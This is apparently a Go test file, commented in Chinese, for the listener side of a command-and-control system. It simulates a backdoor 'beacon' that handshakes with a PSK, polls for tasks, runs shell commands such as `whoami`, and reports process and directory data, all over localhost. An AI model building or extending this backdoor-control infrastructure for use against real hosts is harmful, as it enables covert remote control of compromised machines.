package main

import (
	"bytes"
	"context"
	"net"
	"strings"
	"testing"
	"time"

	pb "xuantong/sdk/proto"
	"xuantong/tcpproto"
)

// testPSK 是测试用固定 PSK（与 tcpproto 的向量测试同一把）。
var testPSK = []byte{
	0x00, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07,
	0x08, 0x09, 0x0a, 0x0b, 0x0c, 0x0d, 0x0e, 0x0f,
	0x10, 0x11, 0x12, 0x13, 0x14, 0x15, 0x16, 0x17,
	0x18, 0x19, 0x1a, 0x1b, 0x1c, 0x1d, 0x1e, 0x1f,
}

// startIngress 起一个监听 127.0.0.1:0 的数据面服务，返回 service 与地址。
func startIngress(t *testing.T) (*service, *ledger, string) {
	t.Helper()
	led := newLedger()
	svc := &service{led: led, sdkConfigPath: t.TempDir() + "/listener_sdk.json"}
	ing, err := newIngressServer(led, &businessConfig{Listen: "127.0.0.1:0", PSK: hexString(testPSK)})
	if err != nil {
		t.Fatalf("装配接入失败：%v", err)
	}
	if err := ing.start(); err != nil {
		t.Fatalf("启动接入失败：%v", err)
	}
	t.Cleanup(func() { _ = ing.close() })
	svc.ingress = ing
	return svc, led, ing.addr()
}

// hexString 把字节编码成 hex（测试辅助）。
func hexString(b []byte) string {
	const digits = "0123456789abcdef"
	out := make([]byte, 0, len(b)*2)
	for _, c := range b {
		out = append(out, digits[c>>4], digits[c&0x0f])
	}
	return string(out)
}

// beaconClient 是测试用的后门侧：用 tcpproto 完成握手并维护会话。
type beaconClient struct {
	conn    net.Conn
	session *tcpproto.Session
	hello   tcpproto.Hello
}

// dialBeacon 连接并握手；psk 可故意传错以验证拒绝路径。
func dialBeacon(t *testing.T, addr string, psk []byte, beaconID string) (*beaconClient, error) {
	t.Helper()
	conn, err := net.Dial("tcp", addr)
	if err != nil {
		return nil, err
	}
	if err := conn.SetDeadline(time.Now().Add(5 * time.Second)); err != nil {
		_ = conn.Close()
		return nil, err
	}
	infoJSON, err := tcpproto.MarshalHostInfo(tcpproto.HostInfo{
		ID: beaconID, BeaconID: beaconID, Hostname: "win7-" + beaconID, Username: "admin",
		OsType: "windows", OsVersion: "Windows 7 SP1", Cpu: "amd64",
		LocalIP: "203.0.113.35", SleepTime: "5", CurrentProcess: "4242",
		CodeType: "Golang", Caps: "proc_list_v2",
	})
	if err != nil {
		_ = conn.Close()
		return nil, err
	}
	hello, err := tcpproto.NewHello(beaconID, "proc_list_v2", infoJSON, time.Now())
	if err != nil {
		_ = conn.Close()
		return nil, err
	}
	body, err := hello.Encode(psk)
	if err != nil {
		_ = conn.Close()
		return nil, err
	}
	if err := tcpproto.WritePlainFrame(conn, tcpproto.FrameHello, body); err != nil {
		_ = conn.Close()
		return nil, err
	}
	typ, ackBody, err := tcpproto.ReadPlainFrame(conn)
	if err != nil {
		_ = conn.Close()
		return nil, err
	}
	if typ != tcpproto.FrameHelloAck {
		pe, _ := tcpproto.DecodeProtoError(ackBody)
		_ = conn.Close()
		return nil, &handshakeError{code: pe.Code, msg: pe.Msg}
	}
	ack, err := tcpproto.ParseHelloAck(psk, hello.NonceC, ackBody)
	if err != nil {
		_ = conn.Close()
		return nil, err
	}
	sess, err := tcpproto.NewSessionKeys(psk, hello.NonceC, ack.NonceS, tcpproto.SideBeacon)
	if err != nil {
		_ = conn.Close()
		return nil, err
	}
	_ = conn.SetDeadline(time.Time{})
	return &beaconClient{conn: conn, session: sess, hello: hello}, nil
}

// handshakeError 是握手被服务端拒绝的错误。
type handshakeError struct {
	code uint8
	msg  string
}

func (e *handshakeError) Error() string { return "握手被拒：" + e.msg }

// poll 领一次任务；没有任务时返回 nil。
func (c *beaconClient) poll(t *testing.T) *tcpproto.Task {
	t.Helper()
	return c.pollWithSleep(t, 5)
}

// pollWithSleep 用指定的心跳间隔发一次 POLL。
//
// 0x002 改间隔后，后门下一次 POLL 会带新值；监听器台账的 sleep_time 就取自
// 这里（不是只在上线时取一次）。
func (c *beaconClient) pollWithSleep(t *testing.T, sleep uint16) *tcpproto.Task {
	t.Helper()
	_ = c.conn.SetDeadline(time.Now().Add(5 * time.Second))
	body, err := tcpproto.Poll{BeaconID: c.hello.BeaconID, Sleep: sleep}.Encode()
	if err != nil {
		t.Fatal(err)
	}
	if err := c.session.Write(c.conn, tcpproto.FramePoll, body); err != nil {
		t.Fatalf("发送 POLL 失败：%v", err)
	}
	typ, payload, err := c.session.Read(c.conn, false)
	if err != nil {
		t.Fatalf("读取 POLL_ACK 失败：%v", err)
	}
	if typ != tcpproto.FramePollAck {
		t.Fatalf("期望 POLL_ACK，实际 %s", typ)
	}
	ack, err := tcpproto.DecodePollAck(payload)
	if err != nil {
		t.Fatalf("解析 POLL_ACK 失败：%v", err)
	}
	return ack.Task
}

// report 回报结果并校验回执。
func (c *beaconClient) report(t *testing.T, res tcpproto.Result) tcpproto.ResultAck {
	t.Helper()
	_ = c.conn.SetDeadline(time.Now().Add(5 * time.Second))
	body, err := res.Encode()
	if err != nil {
		t.Fatal(err)
	}
	if err := c.session.Write(c.conn, tcpproto.FrameResult, body); err != nil {
		t.Fatalf("发送 RESULT 失败：%v", err)
	}
	typ, payload, err := c.session.Read(c.conn, false)
	if err != nil {
		t.Fatalf("读取 RESULT_ACK 失败：%v", err)
	}
	if typ != tcpproto.FrameResultAck {
		t.Fatalf("期望 RESULT_ACK，实际 %s", typ)
	}
	ack, err := tcpproto.DecodeResultAck(payload)
	if err != nil {
		t.Fatalf("解析 RESULT_ACK 失败：%v", err)
	}
	return ack
}

// TestIngressFullLifecycle 跑一遍完整链路：握手上线 → 派发任务 → 回写结果 →
// 带外缓存（进程/目录）→ 断开后离线。
func TestIngressFullLifecycle(t *testing.T) {
	svc, led, addr := startIngress(t)
	ctx := context.Background()

	client, err := dialBeacon(t, addr, testPSK, "beacon-1")
	if err != nil {
		t.Fatalf("握手失败：%v", err)
	}
	defer client.conn.Close()

	// 上线登记发生在服务端发送 ACK 之后的下一拍，客户端拿到 ACK 后要等一拍。
	waitFor(t, func() bool {
		_, ok := led.getHost("beacon-1")
		return ok
	})
	list, err := svc.ListHosts(ctx, &pb.Empty{})
	if err != nil || len(list.GetHosts()) != 1 {
		t.Fatalf("ListHosts 不符：%+v %v", list, err)
	}
	host := list.GetHosts()[0]
	if host.GetId() != "beacon-1" || !host.GetOnline() || host.GetHostname() != "win7-beacon-1" {
		t.Fatalf("主机信息不符：%+v", host)
	}
	if host.GetCaps() != "proc_list_v2" {
		t.Fatalf("caps 未透传：%q", host.GetCaps())
	}

	// 没有任务时 POLL 返回空。
	if task := client.poll(t); task != nil {
		t.Fatalf("空队列不应派发任务：%+v", task)
	}

	// 入队一条 0xA1（含引号与管道，验证原文不被改写）。
	cmd := `cmd /c echo "a|b" && whoami`
	ack, err := svc.SendCommand(ctx, &pb.SendCommandReq{
		HostId: "beacon-1", Type: "0xA1", Content: cmd, Operator: "admin",
	})
	if err != nil || !ack.GetOk() {
		t.Fatalf("入队失败：%+v %v", ack, err)
	}
	task := client.poll(t)
	if task == nil || task.ID != ack.GetTaskId() || string(task.Content) != cmd {
		t.Fatalf("派发的任务不符：%+v", task)
	}

	// 回写结果：正文、状态、进程/目录带外数据。
	dirPayload, _ := tcpproto.EncodeDir(tcpproto.DirListing{
		Path:    `C:\Windows`,
		Entries: [][]string{{"notepad.exe", "193536", "file", "1700000000"}},
	})
	res := tcpproto.Result{
		TaskID: task.ID, Token: task.Token, Status: tcpproto.StatusOK,
		Output: []byte("a|b\r\nnt authority\\system\r\n"),
		Extras: map[string][]byte{
			tcpproto.ExtraProcess: []byte(`{"version":2,"entries":[]}`),
			tcpproto.ExtraDir:     dirPayload,
		},
	}
	rac := client.report(t, res)
	if rac.Code != 0 || rac.TaskID != task.ID {
		t.Fatalf("结果回执不符：%+v", rac)
	}

	got, err := svc.GetTaskResults(ctx, &pb.TaskQueryReq{HostId: "beacon-1", TaskId: task.ID})
	if err != nil || len(got.GetResults()) != 1 {
		t.Fatalf("取回结果失败：%+v %v", got, err)
	}
	if got.GetResults()[0].GetResult() != "a|b\r\nnt authority\\system\r\n" {
		t.Fatalf("结果正文不符：%q", got.GetResults()[0].GetResult())
	}

	// 进程快照进 HostInfoMsg.process_json，目录清单进 GetFileDir 缓存。
	info, _ := svc.GetHostInfo(ctx, &pb.HostIdReq{HostId: "beacon-1"})
	if info.GetProcessJson() != `{"version":2,"entries":[]}` || info.GetProcessAt() == 0 {
		t.Fatalf("进程快照未缓存：%+v", info)
	}
	dirRsp, err := svc.GetFileDir(ctx, &pb.HostDirReq{HostId: "beacon-1", Path: `C:\Windows`})
	if err != nil || !dirRsp.GetOk() || !strings.Contains(dirRsp.GetContent(), "notepad.exe") {
		t.Fatalf("目录缓存未写入：%+v %v", dirRsp, err)
	}

	// 结果回写后不再重复派发。
	if task := client.poll(t); task != nil {
		t.Fatalf("已回结果的任务不应重复派发：%+v", task)
	}

	// 断开连接：主机转为离线，但记录保留。
	_ = client.conn.Close()
	waitFor(t, func() bool {
		info, ok := led.getHost("beacon-1")
		return ok && !info.GetOnline()
	})
	list, _ = svc.ListHosts(ctx, &pb.Empty{})
	if len(list.GetHosts()) != 1 || list.GetHosts()[0].GetOnline() {
		t.Fatalf("断开后应当只剩离线记录：%+v", list.GetHosts())
	}
}

// TestIngressRejectsWrongPSK 校错误 PSK 被拒且不建立会话。
func TestIngressRejectsWrongPSK(t *testing.T) {
	svc, _, addr := startIngress(t)
	wrong := append([]byte(nil), testPSK...)
	wrong[0] ^= 0xff
	_, err := dialBeacon(t, addr, wrong, "intruder")
	if err == nil {
		t.Fatal("错误 PSK 应当握手失败")
	}
	var he *handshakeError
	if !asHandshakeError(err, &he) || he.code != tcpproto.ErrCodeAuth {
		t.Fatalf("应当返回认证失败错误帧：%v", err)
	}
	if list, _ := svc.ListHosts(context.Background(), &pb.Empty{}); len(list.GetHosts()) != 0 {
		t.Fatalf("认证失败不应登记主机：%+v", list.GetHosts())
	}
}

// TestIngressRejectsStaleTimestamp 校时间戳超窗被拒（防重放握手）。
func TestIngressRejectsStaleTimestamp(t *testing.T) {
	_, _, addr := startIngress(t)
	conn, err := net.Dial("tcp", addr)
	if err != nil {
		t.Fatal(err)
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(5 * time.Second))
	infoJSON, _ := tcpproto.MarshalHostInfo(tcpproto.HostInfo{BeaconID: "old"})
	hello := tcpproto.Hello{
		Version: tcpproto.Version, BeaconID: "old",
		NonceC: bytes.Repeat([]byte{0x07}, tcpproto.NonceSize),
		TS:     time.Now().Add(-10 * time.Minute).Unix(),
		Caps:   "", HostInfo: infoJSON,
	}
	body, err := hello.Encode(testPSK)
	if err != nil {
		t.Fatal(err)
	}
	if err := tcpproto.WritePlainFrame(conn, tcpproto.FrameHello, body); err != nil {
		t.Fatal(err)
	}
	typ, ackBody, err := tcpproto.ReadPlainFrame(conn)
	if err != nil {
		t.Fatalf("应当收到错误帧：%v", err)
	}
	if typ != tcpproto.FrameError {
		t.Fatalf("期望 ERROR 帧，实际 %s", typ)
	}
	pe, err := tcpproto.DecodeProtoError(ackBody)
	if err != nil || pe.Code != tcpproto.ErrCodeAuth {
		t.Fatalf("错误帧不符：%+v %v", pe, err)
	}
}

// TestIngressReplacesOldSession 校同一 beacon_id 的新连接顶掉旧连接。
func TestIngressReplacesOldSession(t *testing.T) {
	_, led, addr := startIngress(t)
	first, err := dialBeacon(t, addr, testPSK, "beacon-1")
	if err != nil {
		t.Fatal(err)
	}
	defer first.conn.Close()

	second, err := dialBeacon(t, addr, testPSK, "beacon-1")
	if err != nil {
		t.Fatal(err)
	}
	defer second.conn.Close()

	// 旧连接应当被服务端关闭：读会失败（EOF / reset）。
	_ = first.conn.SetReadDeadline(time.Now().Add(3 * time.Second))
	if err := first.session.Write(first.conn, tcpproto.FramePoll, mustPoll(t, "beacon-1")); err != nil {
		return // 已经写失败，符合预期
	}
	if _, _, err := first.session.Read(first.conn, false); err == nil {
		t.Fatal("旧连接应当被断开")
	}

	// 新连接仍然可用。
	if task := second.poll(t); task != nil {
		t.Fatalf("新会话不应有任务：%+v", task)
	}
	info, ok := led.getHost("beacon-1")
	if !ok || !info.GetOnline() {
		t.Fatal("新会话应当保持在线")
	}
}

// TestIngressKick 校控制台 kick 断开连接。
func TestIngressKick(t *testing.T) {
	svc, led, addr := startIngress(t)
	client, err := dialBeacon(t, addr, testPSK, "beacon-1")
	if err != nil {
		t.Fatal(err)
	}
	defer client.conn.Close()
	waitFor(t, func() bool {
		info, ok := led.getHost("beacon-1")
		return ok && info.GetOnline()
	})

	if _, err := svc.consoleKick(context.Background(), []string{"beacon-1"}); err != nil {
		t.Fatalf("kick 失败：%v", err)
	}
	// 连接被服务端关闭后，客户端写或读都会失败。
	_ = client.conn.SetDeadline(time.Now().Add(3 * time.Second))
	if err := client.session.Write(client.conn, tcpproto.FramePoll, mustPoll(t, "beacon-1")); err != nil {
		return
	}
	if _, _, err := client.session.Read(client.conn, false); err == nil {
		t.Fatal("kick 之后连接应当不可用")
	}
}

// mustPoll 构造 POLL 报文（测试辅助）。
func mustPoll(t *testing.T, beaconID string) []byte {
	t.Helper()
	b, err := tcpproto.Poll{BeaconID: beaconID, Sleep: 5}.Encode()
	if err != nil {
		t.Fatal(err)
	}
	return b
}

// waitFor 轮询等待条件成立（最多 3 秒）。
func waitFor(t *testing.T, cond func() bool) {
	t.Helper()
	deadline := time.Now().Add(3 * time.Second)
	for time.Now().Before(deadline) {
		if cond() {
			return
		}
		time.Sleep(10 * time.Millisecond)
	}
	t.Fatal("等待条件超时")
}

// asHandshakeError 判断 err 是否为 *handshakeError（避免引入 errors.As 的泛型噪声）。
func asHandshakeError(err error, target **handshakeError) bool {
	if he, ok := err.(*handshakeError); ok {
		*target = he
		return true
	}
	return false
}

// TestWriteFrameResetsStaleDeadline 是「后门每 15 秒被踢一次」的回归测试。
//
// 握手阶段用 SetDeadline 同时设了读写超时；会话循环若只重置读超时，写超时会在
// 握手后 15 秒过期，此后每次回包都 i/o timeout。这里把写超时人为设成过去时刻，
// writeFrame 必须能把它重置并成功写出。
func TestWriteFrameResetsStaleDeadline(t *testing.T) {
	nonceC := bytes.Repeat([]byte{0x11}, tcpproto.NonceSize)
	nonceS := bytes.Repeat([]byte{0x22}, tcpproto.NonceSize)
	sender, err := tcpproto.NewSessionKeys(testPSK, nonceC, nonceS, tcpproto.SideListener)
	if err != nil {
		t.Fatal(err)
	}
	receiver, err := tcpproto.NewSessionKeys(testPSK, nonceC, nonceS, tcpproto.SideBeacon)
	if err != nil {
		t.Fatal(err)
	}

	serverSide, clientSide := net.Pipe()
	defer serverSide.Close()
	defer clientSide.Close()

	// 模拟握手期留下的过期写超时。
	if err := serverSide.SetWriteDeadline(time.Now().Add(-time.Second)); err != nil {
		t.Fatal(err)
	}
	done := make(chan error, 1)
	go func() {
		body, err := tcpproto.PollAck{}.Encode()
		if err != nil {
			done <- err
			return
		}
		done <- writeFrame(serverSide, sender, tcpproto.FramePollAck, body)
	}()

	_ = clientSide.SetReadDeadline(time.Now().Add(3 * time.Second))
	typ, _, err := receiver.Read(clientSide, false)
	if err != nil || typ != tcpproto.FramePollAck {
		t.Fatalf("过期写超时之后仍应能写出：%v %s", err, typ)
	}
	if err := <-done; err != nil {
		t.Fatalf("写帧失败：%v", err)
	}
}

// TestIngressRejectsReplayedHandshake 校验重放的握手被拒。
//
// 回归背景：时间戳窗口只挡**陈旧**的重放，抓到一次握手后在 ±300 秒内原样
// 重放仍能把真实后门顶下线。现在节点记住近期见过的 nonce_c，同一个
// nonce_c 第二次出现即判重放。
func TestIngressRejectsReplayedHandshake(t *testing.T) {
	_, _, addr := startIngress(t)

	// 第一次握手：用固定的 nonce_c（合法握手该用随机值，这里固定是为了
	// 让第二次能用同一份字节重放）。
	nonceC := bytes.Repeat([]byte{0x5A}, tcpproto.NonceSize)
	infoJSON, _ := tcpproto.MarshalHostInfo(tcpproto.HostInfo{BeaconID: "replay-test"})
	hello := tcpproto.Hello{
		Version: tcpproto.Version, BeaconID: "replay-test",
		NonceC: nonceC, TS: time.Now().Unix(), Caps: "", HostInfo: infoJSON,
	}
	body, err := hello.Encode(testPSK)
	if err != nil {
		t.Fatal(err)
	}

	// 第一次：应当握手成功。
	conn, err := net.Dial("tcp", addr)
	if err != nil {
		t.Fatal(err)
	}
	_ = conn.SetDeadline(time.Now().Add(5 * time.Second))
	if err := tcpproto.WritePlainFrame(conn, tcpproto.FrameHello, body); err != nil {
		t.Fatal(err)
	}
	typ, _, err := tcpproto.ReadPlainFrame(conn)
	if err != nil {
		t.Fatalf("首次握手应成功：%v", err)
	}
	if typ != tcpproto.FrameHelloAck {
		t.Fatalf("首次握手期望 HELLO_ACK，实际 %s", typ)
	}
	conn.Close()

	// 第二次：同一份字节重放，必须被拒。
	conn2, err := net.Dial("tcp", addr)
	if err != nil {
		t.Fatal(err)
	}
	defer conn2.Close()
	_ = conn2.SetDeadline(time.Now().Add(5 * time.Second))
	if err := tcpproto.WritePlainFrame(conn2, tcpproto.FrameHello, body); err != nil {
		t.Fatal(err)
	}
	typ2, ackBody, err := tcpproto.ReadPlainFrame(conn2)
	if err != nil {
		t.Fatalf("重放应收到错误帧：%v", err)
	}
	if typ2 != tcpproto.FrameError {
		t.Fatalf("重放期望 ERROR 帧，实际 %s", typ2)
	}
	pe, err := tcpproto.DecodeProtoError(ackBody)
	if err != nil || pe.Code != tcpproto.ErrCodeAuth {
		t.Fatalf("重放的错误帧不符：%+v %v", pe, err)
	}
	// 文案不得透露「这是重放」——那本身就是一个可用于区分「抓到过握手」
	// 的信号。
	if strings.Contains(pe.Msg, "重放") || strings.Contains(pe.Msg, "nonce") {
		t.Fatalf("错误文案不得暴露重放判定：%q", pe.Msg)
	}
}

// TestIngressHostInfoPlatformSemantics 校主机台账里三个平台口径字段：
//
//   - remote_ip：出口 IP 由节点按连接确定，**不采信后门自报**（后门恒报 "none"）。
//     直连主机登记节点看到的对端 IP（平台 httplisten/v2.go:331）；
//   - alive_time：最近一次心跳时间，每次 POLL / RESULT 都要刷新，不是首次上线
//     时间（平台 httplisten/v2.go:330；主机列表的「最后心跳」与排序都读它）；
//   - sleep_time：0x002 改间隔后立刻反映到台账（POLL 与 RESULT 两条路都算）。
func TestIngressHostInfoPlatformSemantics(t *testing.T) {
	_, led, addr := startIngress(t)
	client, err := dialBeacon(t, addr, testPSK, "semantics-host")
	if err != nil {
		t.Fatalf("握手失败：%v", err)
	}
	defer client.conn.Close()
	waitFor(t, func() bool {
		_, ok := led.getHost("semantics-host")
		return ok
	})

	// 1) remote_ip：直连登记对端 IP（dialBeacon 上报的 HostInfo 里没有 remote_ip）。
	host, ok := led.getHost("semantics-host")
	if !ok {
		t.Fatal("主机未登记")
	}
	if host.GetRemoteIp() != "127.0.0.1" {
		t.Fatalf("直连主机的出口 IP 应当是节点看到的对端 IP：%q", host.GetRemoteIp())
	}
	if host.GetCodeType() != "Golang" || host.GetSleepTime() != "5" {
		t.Fatalf("主机字段不符：%+v", host)
	}

	// 2) alive_time：上线即有一次心跳，且随时间推进经 POLL 刷新。
	firstAlive := host.GetAliveTime()
	if firstAlive == 0 {
		t.Fatal("上线时就必须写入 alive_time（0 会被前端判为离线）")
	}
	if d := time.Now().Unix() - firstAlive; d < 0 || d > 5 {
		t.Fatalf("alive_time 应当是当前时间：alive=%d now=%d", firstAlive, time.Now().Unix())
	}
	// alive_time 是 Unix 秒，跨一秒才能稳定观察到刷新。
	time.Sleep(1100 * time.Millisecond)
	client.pollWithSleep(t, 30)
	host, _ = led.getHost("semantics-host")
	if host.GetAliveTime() <= firstAlive {
		t.Fatalf("心跳后 alive_time 必须刷新：old=%d new=%d", firstAlive, host.GetAliveTime())
	}
	if host.GetSleepTime() != "30" {
		t.Fatalf("0x002 改间隔后 sleep_time 必须跟着变：%q", host.GetSleepTime())
	}

	// 3) sleep_time 在结果回写里也立刻生效（不必等下一次 POLL）。
	time.Sleep(1100 * time.Millisecond)
	beforeResult := host.GetAliveTime()
	client.report(t, tcpproto.Result{
		TaskID: "no-such-task", Token: 1, Status: tcpproto.StatusOK, Sleep: 45,
	})
	host, _ = led.getHost("semantics-host")
	if host.GetSleepTime() != "45" {
		t.Fatalf("结果回写里的 sleep 应当刷新 sleep_time：%q", host.GetSleepTime())
	}
	if host.GetAliveTime() <= beforeResult {
		t.Fatalf("结果回写同样是一次心跳证据，alive_time 应当刷新：%d", host.GetAliveTime())
	}

	// 4) 离线后保留「最后一次心跳」时间（不是清零，也不是首次上线时间）。
	lastAlive := host.GetAliveTime()
	_ = client.conn.Close()
	waitFor(t, func() bool {
		info, ok := led.getHost("semantics-host")
		return ok && !info.GetOnline()
	})
	offline, _ := led.getHost("semantics-host")
	if offline.GetAliveTime() != lastAlive {
		t.Fatalf("离线后应当保留最后一次心跳：want=%d got=%d", lastAlive, offline.GetAliveTime())
	}
}
